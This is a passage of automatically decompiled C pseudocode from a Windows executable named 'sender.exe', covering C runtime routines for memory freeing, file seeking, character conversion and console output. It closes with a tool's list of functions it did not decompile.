        *(int *)v6 = v8;
      }
      return v1;
    }
    sub_4040e2(a2);
    v9 = sub_40181c();
    *(int *)v9 = 12;
    v1 = 0;
    return v1;
  }
  sub_404563(a1);
  return 0;
}


void __cdecl sub_406eb7(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)(a1 + 12);
  if (v1 != dword_412d0c) {
    // never ran
    sub_404563(v1);
  }
  v2 = *(int *)(a1 + 16);
  if (v2 != dword_412d10) {
    // never ran
    sub_404563(v2);
  }
  v3 = *(int *)(a1 + 20);
  if (v3 != dword_412d14) {
    // never ran
    sub_404563(v3);
  }
  v4 = *(int *)(a1 + 24);
  if (v4 != dword_412d18) {
    // never ran
    sub_404563(v4);
  }
  v5 = *(int *)(a1 + 28);
  if (v5 != dword_412d1c) {
    // never ran
    sub_404563(v5);
  }
  v6 = *(int *)(a1 + 32);
  if (v6 != dword_412d20) {
    // never ran
    sub_404563(v6);
  }
  v7 = *(int *)(a1 + 36);
  if (v7 != dword_412d24) {
    // never ran
    sub_404563(v7);
  }
  v8 = *(int *)(a1 + 56);
  if (v8 != dword_412d38) {
    // never ran
    sub_404563(v8);
  }
  v9 = *(int *)(a1 + 60);
  if (v9 != dword_412d3c) {
    // never ran
    sub_404563(v9);
  }
  v10 = *(int *)(a1 + 64);
  if (v10 != dword_412d40) {
    // never ran
    sub_404563(v10);
  }
  v11 = *(int *)(a1 + 68);
  if (v11 != dword_412d44) {
    // never ran
    sub_404563(v11);
  }
  v12 = *(int *)(a1 + 72);
  if (v12 != dword_412d48) {
    // never ran
    sub_404563(v12);
  }
  v13 = *(int *)(a1 + 76);
  if (v13 == dword_412d4c) {
    // never ran
    return;
  }
  sub_404563(v13);
  return;
}


void __cdecl sub_406fb3(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)a1;
  if (v1 != dword_412d00) {
    // never ran
    sub_404563(v1);
  }
  v2 = *(int *)(a1 + 4);
  if (v2 != dword_412d04) {
    // never ran
    sub_404563(v2);
  }
  v3 = *(int *)(a1 + 8);
  if (v3 != dword_412d08) {
    // never ran
    sub_404563(v3);
  }
  v4 = *(int *)(a1 + 48);
  if (v4 != dword_412d30) {
    // never ran
    sub_404563(v4);
  }
  v5 = *(int *)(a1 + 52);
  if (v5 == dword_412d34) {
    // never ran
    return;
  }
  sub_404563(v5);
  return;
}


void __cdecl sub_40701a(int a1)
{

  if (a1 == 0) {
    // never ran
    return;
  }
  sub_404563(*(int *)(a1 + 4));
  sub_404563(*(int *)(a1 + 8));
  sub_404563(*(int *)(a1 + 12));
  sub_404563(*(int *)(a1 + 16));
  sub_404563(*(int *)(a1 + 20));
  sub_404563(*(int *)(a1 + 24));
  sub_404563(*(int *)a1);
  sub_404563(*(int *)(a1 + 32));
  sub_404563(*(int *)(a1 + 36));
  sub_404563(*(int *)(a1 + 40));
  sub_404563(*(int *)(a1 + 44));
  sub_404563(*(int *)(a1 + 48));
  sub_404563(*(int *)(a1 + 52));
  sub_404563(*(int *)(a1 + 28));
  sub_404563(*(int *)(a1 + 56));
  sub_404563(*(int *)(a1 + 60));
  sub_404563(*(int *)(a1 + 64));
  sub_404563(*(int *)(a1 + 68));
  sub_404563(*(int *)(a1 + 72));
  sub_404563(*(int *)(a1 + 76));
  sub_404563(*(int *)(a1 + 80));
  sub_404563(*(int *)(a1 + 84));
  sub_404563(*(int *)(a1 + 88));
  sub_404563(*(int *)(a1 + 92));
  sub_404563(*(int *)(a1 + 96));
  sub_404563(*(int *)(a1 + 100));
  sub_404563(*(int *)(a1 + 104));
  sub_404563(*(int *)(a1 + 108));
  sub_404563(*(int *)(a1 + 112));
  sub_404563(*(int *)(a1 + 116));
  sub_404563(*(int *)(a1 + 120));
  sub_404563(*(int *)(a1 + 124));
  sub_404563(*(int *)(a1 + 128));
  sub_404563(*(int *)(a1 + 132));
  sub_404563(*(int *)(a1 + 136));
  sub_404563(*(int *)(a1 + 140));
  sub_404563(*(int *)(a1 + 144));
  sub_404563(*(int *)(a1 + 148));
  sub_404563(*(int *)(a1 + 152));
  sub_404563(*(int *)(a1 + 156));
  sub_404563(*(int *)(a1 + 160));
  sub_404563(*(int *)(a1 + 164));
  sub_404563(*(int *)(a1 + 168));
  sub_404563(*(int *)(a1 + 184));
  sub_404563(*(int *)(a1 + 188));
  sub_404563(*(int *)(a1 + 192));
  sub_404563(*(int *)(a1 + 196));
  sub_404563(*(int *)(a1 + 200));
  sub_404563(*(int *)(a1 + 204));
  sub_404563(*(int *)(a1 + 180));
  sub_404563(*(int *)(a1 + 212));
  sub_404563(*(int *)(a1 + 216));
  sub_404563(*(int *)(a1 + 220));
  sub_404563(*(int *)(a1 + 224));
  sub_404563(*(int *)(a1 + 228));
  sub_404563(*(int *)(a1 + 232));
  sub_404563(*(int *)(a1 + 208));
  sub_404563(*(int *)(a1 + 236));
  sub_404563(*(int *)(a1 + 240));
  sub_404563(*(int *)(a1 + 244));
  sub_404563(*(int *)(a1 + 248));
  sub_404563(*(int *)(a1 + 252));
  sub_404563(*(int *)(a1 + 256));
  sub_404563(*(int *)(a1 + 260));
  sub_404563(*(int *)(a1 + 264));
  sub_404563(*(int *)(a1 + 268));
  sub_404563(*(int *)(a1 + 272));
  sub_404563(*(int *)(a1 + 276));
  sub_404563(*(int *)(a1 + 280));
  sub_404563(*(int *)(a1 + 284));
  sub_404563(*(int *)(a1 + 288));
  sub_404563(*(int *)(a1 + 292));
  sub_404563(*(int *)(a1 + 296));
  sub_404563(*(int *)(a1 + 300));
  sub_404563(*(int *)(a1 + 304));
  sub_404563(*(int *)(a1 + 308));
  sub_404563(*(int *)(a1 + 312));
  sub_404563(*(int *)(a1 + 316));
  sub_404563(*(int *)(a1 + 320));
  sub_404563(*(int *)(a1 + 324));
  sub_404563(*(int *)(a1 + 328));
  sub_404563(*(int *)(a1 + 332));
  sub_404563(*(int *)(a1 + 336));
  sub_404563(*(int *)(a1 + 340));
  sub_404563(*(int *)(a1 + 344));
  sub_404563(*(int *)(a1 + 348));
  sub_404563(*(int *)(a1 + 352));
  return;
}


__int64 __cdecl sub_40773a(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  int v4;
  __int64 v5;
  int v6;
  int v7;
  int v8;
  int v9;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_413f08 > (unsigned int)a1) {
      v1 = a1 >> 5;
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)(v1 * 4 + (int)&dword_413458) + v2 + 4) & 1) != 0) {
        sub_4083c9(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)(v1 * 4 + (int)&dword_413458) + v2 + 4) & 1) == 0) {
          v3 = sub_40181c();
          *(int *)v3 = 9;
          v4 = sub_4017e8();
          *(int *)v4 = 0;
          v5 = -1;
        }
        else {
          v5 = sub_407836(a1, a1, a2, a3, a4);
        }
        sub_40780c(a1);
        return v5;
      }
    }
    v6 = sub_4017e8();
    *(int *)v6 = 0;
    v7 = sub_40181c();
    *(int *)v7 = 9;
    sub_401a47();
  }
  else {
    // never ran
    v8 = sub_4017e8();
    *(int *)v8 = 0;
    v9 = sub_40181c();
    *(int *)v9 = 9;
  }
  return -1;
}


int __cdecl sub_40780c(int a1)
{

  return sub_408544(a1);
}


__int64 __cdecl sub_407836(int a1, int a2, int a3, int a4, int a5)
{
  typedef struct {
    int f_0;
    int f_4;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  LocalFrame frame;

  frame.f_4 = a1;
  frame.f_0 = a1;
  v1 = sub_4084dd(a2);
  if (v1 != -1) {
    // never ran
    v2 = SetFilePointerEx(v1, a3, a4,&frame, a5);
    if (v2 != 0) {
      v3 = *(int *)((a2 >> 5) * 4 + (int)&dword_413458) + ((a2 & 0x1f) << 6) + 4;
      *(_BYTE *)v3 &= 253;
      return *(__int64 *)&frame;
    }
    error_code = GetLastError();
    sub_4017fb(error_code);
  }
  else {
    // never ran
    v5 = sub_40181c();
    *(int *)v5 = 9;
  }
  return -1;
}


void __cdecl sub_407a15(int a1, int a2, int a3)
{

  dword_412d68 = a3;
  dword_412d64 = a1;
  dword_412d6c = a2;
  return;
}


__int64 __cdecl sub_407a34(int a1)
{

  return (*(code *)a1)();
}


int __cdecl sub_407aab(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = 227;
  v2 = 0;
  while (v2 <= v1) {
    // never ran
    v3 = (v1 + v2) / 2;
    v4 = sub_407b6f(a1,*(int *)(v3 * 8 + (int)&off_40f388), 85);
    if (v4 == 0) {
      return *(int *)(v3 * 8 + (int)&dword_40f38c);
    }
    if (v4 > -1) {
      v2 = v3 + 1;
    }
    else {
      v1 = v3 - 1;
    }
  }
  return -1;
}


int __cdecl sub_407af9(int a1)
{
  int v1;

  if (a1 == 0) {
    // never ran
    return 0;
  }
  v1 = sub_407aab(a1);
  if (v1 < 0 || (unsigned int)v1 > 227) {
    // never ran
    return 0;
  }
  return *(int *)(v1 * 8 + (int)&dword_40ec68);
}


int __cdecl sub_407b6f(int a1, int a2, int a3)
{
  int v1;
  unsigned __int16 v2;
  unsigned __int16 v3;
  unsigned __int16 v4;

  if (a3 == 0) {
    // never ran
    return 0;
  }
  v1 = a1 - a2;
  do {
    // never ran
    v2 = *(_WORD *)(v1 + a2);
    if (v2 >= 65) {
      v3 = *(_WORD *)(v1 + a2);
      if (v3 <= 90) {
        v2 = (unsigned __int16)(v3 + 32);
      }
    }
    v4 = *(_WORD *)a2;
    if (v4 >= 65 && v4 <= 90) {
      v4 += 32;
    }
    a3--;
    a2 += 2;
  } while (a3 != 0 && (v2 != 0 && v2 == v4));
  return (unsigned int)v2 - (unsigned int)v4;
}


int __cdecl sub_40844e(void)
{

  return sub_40454e(10);
}


int __cdecl sub_4084dd(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_413f08 > (unsigned int)a1) {
      v1 = (a1 & 0x1f) << 6;
      v2 = *(int *)((a1 >> 5) * 4 + (int)&dword_413458);
      if ((unsigned __int8)(*(_BYTE *)(v2 + v1 + 4) & 1) != 0) {
        return *(int *)(v2 + v1);
      }
    }
    v3 = sub_4017e8();
    *(int *)v3 = 0;
    v4 = sub_40181c();
    *(int *)v4 = 9;
    sub_401a47();
    return -1;
  }
  v5 = sub_4017e8();
  *(int *)v5 = 0;
  v6 = sub_40181c();
  *(int *)v6 = 9;
  return -1;
}


int __cdecl sub_40856a(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int length;
  int v6;
  int length2;
  int v8;
  int v9;
  LocalFrame frame;

  if (a2 != 0 && a3 != 0) {
    // never ran
    if (*(_BYTE *)a2 != 0) {
      sub_401ccf(&frame, 0, a4);
      if (*(int *)(frame.f_0 + 168) != 0) {
        v1 = sub_405136((unsigned int)*(_BYTE *)a2,&frame);
        if (v1 != 0) {
          v2 = frame.f_0;
          if (*(int *)(v2 + 116) >= 2) {
            v3 = *(int *)(v2 + 116);
            if ((int)a3 < v3) {
              v4 = a3 < (unsigned int)v3;
              goto LABEL_40860c;
            }
            length = MultiByteToWideChar(*(int *)(v2 + 4), 9, a2,*(int *)(v2 + 116), a1,(unsigned int)(a1 != 0));
            v2 = frame.f_0;
            if (length != 0) {
              goto LABEL_408614;
            }
          }
          v4 = a3 < *(_DWORD *)(v2 + 116);
LABEL_40860c:
          if (v4 != 0 || *(_BYTE *)(a2 + 1) == 0) {
            goto LABEL_40863c;
          }
LABEL_408614:
          v6 = *(int *)(v2 + 116);
          goto LABEL_40864a;
        }
        length2 = MultiByteToWideChar(*(int *)(frame.f_0 + 4), 9, a2, 1, a1,(unsigned int)(a1 != 0));
        if (length2 != 0) {
          v6 = 1;
          goto LABEL_40864a;
        }
LABEL_40863c:
        v8 = sub_40181c();
        *(int *)v8 = 42;
        v6 = -1;
      }
      else {
        if (a1 != 0) {
          *(_WORD *)a1 = *(_BYTE *)a2;
        }
        v6 = 1;
      }
LABEL_40864a:
      if (frame.f_c != 0) {
        v9 = frame.f_8 + 112;
        *(int *)v9 &= 0xfffffffdU;
      }
      return v6;
    }
    if (a1 != 0) {
      *(_WORD *)a1 = 0;
    }
  }
  return 0;
}


int __cdecl sub_40865f(int a1, int a2, int a3)
{

  return sub_40856a(a1, a2, a3, 0);
}


int __cdecl sub_408677(int a1, int a2)
{
  int v1;
  int v2;
  int var_8;
  _BYTE auStack_res4 [4];

  *(int *)auStack_res4 = a2;
  var_8 = a1;
  v1 = dword_412d90;
  if (v1 == -2) {
    // never ran
    sub_408833();
    v1 = dword_412d90;
  }
  if (v1 != -1) {
    // never ran
    v2 = WriteConsoleW(v1, auStack_res4, 1,&var_8, 0);
    if (v2 != 0) {
      return (unsigned int)v2 & 0xffff0000U | (unsigned int)*(_WORD *)auStack_res4;
    }
  }
  return 0xffff;
}


int __cdecl sub_408833(void)
{
  int file_handle;

  file_handle = CreateFileW(&byte_410d60, 0x40000000, 3, 0, 3, 0, 0);
  dword_412d90 = file_handle;
  return file_handle;
}


__int64 __cdecl sub_40c030(unsigned int a1)
{
  unsigned __int64 v1;
  int v2;
  int v3;

  if ((a1 & 0x10) == 0) {
    // never ran
    v1 = 0x300000000000000ULL;
  }
  else {
    // never ran
    v1 = 0x300000000000080ULL;
  }
  if ((a1 & 8) != 0) {
    // never ran
    v1 |= 512;
  }
  if ((a1 & 4) != 0) {
    // never ran
    v1 |= 1024;
  }
  if ((a1 & 2) != 0) {
    // never ran
    v1 |= 2048;
  }
  if ((a1 & 1) != 0) {
    // never ran
    v1 |= 4096;
  }
  if ((a1 & 0x80000) != 0) {
    // never ran
    v1 |= 256;
  }
  v2 = (int)a1 & 0x300;
  if (v2 != 0) {
    // never ran
    if (v2 == 256) {
      v1 |= 8192;
    }
    else if (v2 == 512) {
      v1 |= 16384;
    }
    else if (v2 == 768) {
      v1 |= 0x6000;
    }
  }
  v3 = (int)a1 & 0x3000000;
  if (v3 == 16777216) {
    // never ran
    return v1 | 0x8040;
  }
  if (v3 == 33554432) {
    // never ran
    return v1 | 0x40;
  }
  if (v3 != 0x3000000) {
    // never ran
    return v1;
  }
  return v1 | 0x8000;
}


__int64 __cdecl sub_40c3db(unsigned int a1)
{
  unsigned int v1;
  int v2;
  int v3;

  if ((a1 & 0x10) == 0) {
    // never ran
    v1 = 0;
  }
  else {
    // never ran
    v1 = 1;
  }
  if ((a1 & 8) != 0) {
    // never ran
    v1 |= 4;
  }
  if ((a1 & 4) != 0) {
    // never ran
    v1 |= 8;
  }
  if ((a1 & 2) != 0) {
    // never ran
    v1 |= 16;
  }
  if ((a1 & 1) != 0) {
    // never ran
    v1 |= 32;
  }
  if ((a1 & 0x80000) != 0) {
    // never ran
    v1 |= 2;
  }
  v2 = (int)a1 & 0x300;
  if (v2 != 0) {
    // never ran
    if (v2 == 256) {
      v1 |= 1024;
    }
    else if (v2 == 512) {
      v1 |= 2048;
    }
    else if (v2 == 768) {
      v1 |= 3072;
    }
  }
  v3 = (int)a1 & 0x30000;
  if (v3 == 0) {
    // never ran
    v1 |= 768;
  }
  else {
    // never ran
    if (v3 == 65536) {
      v1 |= 512;
    }
  }
  if ((a1 & 0x40000) == 0) {
    // never ran
    return CONCAT44((unsigned int)v3, v1);
  }
  return CONCAT44((unsigned int)v3, v1 | 0x1000);
}


int __cdecl sub_40c472(unsigned int a1)
{
  int v1;
  int var_14 [2];

  // right only while nothing it calls raises an exception: what it does then is not written
  var_14[1] = (int)sub_402a30;
  var_14[0] = __readfsdword(0);
  if (dword_413e44 < 1) {
    // never ran
    return (int)var_14;
  }
  if ((a1 & 0x40) == 0 || dword_4130c8 == 0) {
    // never ran
    v1 = (int)((int)a1 & 0xffffffbfU);
    _mm_setcsr(v1);
    return v1;
  }
  _mm_setcsr(a1);
  return a1;
}

// machine code of sender.exe: 179 written of 218
//   not written: sub_16a6: a function that opens the stack and does not come back after its call
//   not written: sub_1d57: a value nobody can tell (a register left by a call)
//   not written: sub_3072: a call through an address, and nothing says who removes its parameters (at 0x30a0)
//   not written: sub_30f6: a call to a function that is not read: 35284
//   not written: sub_3230: a function that opens the stack and does not come back after its call
//   not written: sub_3388: a function that opens the stack and does not come back after its call
//   not written: sub_c0d9: a rounding of the floating point numbers that is computed
//   not written: sub_c4e8 (IsProcessorFeaturePresent): only jumps to the import IsProcessorFeaturePresent
//   not written: code at +0x1a82 to +0x1a96: it ran, and no function that is listed here reaches it
//   not written: code at +0x1a9c to +0x1ab4: it ran, and no function that is listed here reaches it
//   not written: code at +0x1ad2 to +0x1b03: it ran, and no function that is listed here reaches it
//   not written: code at +0x1b08 to +0x1b1c: it ran, and no function that is listed here reaches it
//   not written: code at +0x1ef0 to +0x1f24: it ran, and no function that is listed here reaches it
//   not written: code at +0x20e8 to +0x2106: it ran, and no function that is listed here reaches it
//   not written: code at +0x213e to +0x216a: it ran, and no function that is listed here reaches it
//   not written: code at +0x220b to +0x221b: it ran, and no function that is listed here reaches it
//   not written: code at +0x221d to +0x2234: it ran, and no function that is listed here reaches it
//   not written: code at +0x2337 to +0x2340: it ran, and no function that is listed here reaches it
//   not written: code at +0x2523 to +0x252c: it ran, and no function that is listed here reaches it
//   not written: code at +0x2687 to +0x268b: it ran, and no function that is listed here reaches it
//   not written: code at +0x2691 to +0x26ba: it ran, and no function that is listed here reaches it
//   not written: code at +0x26ef to +0x274e: it ran, and no function that is listed here reaches it
//   not written: code at +0x276b to +0x277a: it ran, and no function that is listed here reaches it
//   not written: code at +0x27f7 to +0x2823: it ran, and no function that is listed here reaches it
//   not written: code at +0x2841 to +0x284b: it ran, and no function that is listed here reaches it
//   not written: code at +0x285a to +0x2860: it ran, and no function that is listed here reaches it
//   not written: code at +0x2c05 to +0x2c13: it ran, and no function that is listed here reaches it
//   not written: code at +0x3c6f to +0x3c7d: it ran, and no function that is listed here reaches it
//   not written: code at +0x3c88 to +0x3c8f: it ran, and no function that is listed here reaches it
//   not written: code at +0x5857 to +0x587a: it ran, and no function that is listed here reaches it
//   not written: code at +0x587f to +0x5886: it ran, and no function that is listed here reaches it
//   not written: code at +0x60e1 to +0x6176: it ran, and no function that is listed here reaches it
//   not written: code at +0x61b9 to +0x61fa: it ran, and no function that is listed here reaches it
//   not written: code at +0x61fc to +0x625a: it ran, and no function that is listed here reaches it
//   not written: code at +0x879c to +0x87b5: it ran, and no function that is listed here reaches it
//   not written: code at +0x87df to +0x87e5: it ran, and no function that is listed here reaches it
//   not written: code at +0x881c to +0x882b: it ran, and no function that is listed here reaches it
//   not written: code at +0x8832 to +0x8833: it ran, and no function that is listed here reaches it
//   not written: code at +0x89d4 to +0x89eb: it ran, and no function that is listed here reaches it
// other modules where code ran: 0 written of 6
//   not written: 6 modules of Windows: they are not the program: not read
